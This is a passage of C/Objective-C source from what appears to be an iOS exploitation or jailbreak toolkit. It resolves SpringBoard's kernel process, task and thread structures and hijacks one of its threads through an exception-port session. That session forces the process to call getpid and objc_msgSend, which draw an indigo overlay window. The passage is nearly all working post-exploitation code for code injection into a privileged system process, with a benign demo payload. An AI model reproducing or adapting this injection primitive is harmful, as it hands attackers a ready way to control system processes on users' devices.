    if (!loaded) {
        dlopen("/System/Library/Frameworks/UIKit.framework/UIKit", RTLD_NOW);
        loaded = 1;
    }
    return (uint64_t)(uintptr_t)objc_getClass(name);
}

static uint64_t rc_sell(const char* name) {
    extern SEL sel_registerName(const char*);
    union {
        SEL selector;
        uintptr_t raw;
    } value = {
        .selector = sel_registerName(name),
    };
    return value.raw;
}

// objc_msgSend(receiver, selector, arg1..arg4) in the target process.
static uint64_t rc_msg(rc_session* s, uint64_t recv, const char* sel, int nargs, uint64_t a1, uint64_t a2, uint64_t a3, uint64_t a4) {
    uint64_t args[8] = {recv, rc_sell(sel), a1, a2, a3, a4, 0, 0};
    return rc_session_call(s, g_rcMsgSend, args, 2 + nargs, 8000);
}

int rc_run(void) {
    int ok = 0;

    pid_t livePID = RCDemoPIDForName("SpringBoard");
    uint64_t proc = 0;
    if (livePID <= 1 || !RCDemoResolveProcByPID(livePID, &proc, NULL)) return -1;
    uint64_t task = 0;
    if (proc) RCDemoResolveTaskForProc(proc, &task, NULL);
    uint32_t pid = proc ? rc32_safe(proc + RC_LAYOUT->proc_pid) : 0;
    uint64_t threads[16] = {0};
    int threadCount = task ? rc_task_threads2(task, threads, 16) : 0;
    uint64_t thread = threadCount > 0 ? threads[0] : 0;
    uint64_t tro = thread ? rc_tro_of(thread) : 0;
    if (!tro || pid != (uint32_t)livePID || RCDemoPIDForName("SpringBoard") != livePID) {
        NSLog(@"[rc] SpringBoard target validation failed");
        return -1;
    }

    g_rcMsgSend = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "objc_msgSend");
    uint64_t getpidFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "getpid");
    uint64_t difftimeFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "difftime");
    uint64_t appClass = rc_nsclass("UIApplication");
    uint64_t windowClass = rc_nsclass("UIWindow");
    uint64_t colorClass = rc_nsclass("UIColor");
    if (!g_rcMsgSend || !getpidFn || !difftimeFn || !appClass || !windowClass || !colorClass) {
        return -1;
    }

    rc_session session;
    if (!rc_session_start(&session, thread, tro, task)) return -1;

    uint64_t remotePID = rc_session_call(&session, getpidFn, NULL, 0, 8000);
    if (remotePID != pid) {
        NSLog(@"[rc] remote getpid returned %llu, expected %u", remotePID, pid);
        goto out;
    }

    uint64_t app = rc_msg(&session, appClass, "sharedApplication", 0, 0, 0, 0, 0);
    uint64_t windows = rc_msg(&session, app, "windows", 0, 0, 0, 0, 0);
    uint64_t host = rc_msg(&session, windows, "firstObject", 0, 0, 0, 0, 0);
    uint64_t scene = rc_msg(&session, host, "windowScene", 0, 0, 0, 0, 0);
    uint64_t window = rc_msg(&session, windowClass, "alloc", 0, 0, 0, 0, 0);
    window = rc_msg(&session, window, "initWithWindowScene:", 1, scene, 0, 0, 0);
    uint64_t color = rc_msg(&session, colorClass, "systemIndigoColor", 0, 0, 0, 0, 0);
    if (!scene || !window || !color) goto out;

    rc_msg(&session, window, "setBackgroundColor:", 1, color, 0, 0, 0);
    rc_msg(&session, window, "setUserInteractionEnabled:", 1, 0, 0, 0, 0);

    /* difftime returns the window level in floating-point register d0.
     * The following Objective-C call consumes that value without changing it. */
    rc_session_call(&session, difftimeFn, (uint64_t[]){1000000, 0}, 2, 8000);
    rc_msg(&session, window, "setWindowLevel:", 0, 0, 0, 0, 0);
    rc_msg(&session, window, "setHidden:", 1, 0, 0, 0, 0);
    NSLog(@"[rc] RemoteCall passed: pid=%u window=%#llx color=indigo", pid, window);
    ok = 1;

out:
    if (session.exPort) {
        if (session.havePending) rc_session_stop(&session, 8000);
        mach_port_destruct(mach_task_self(), session.exPort, 0, 0);
    }
    return ok ? 0 : -1;
}
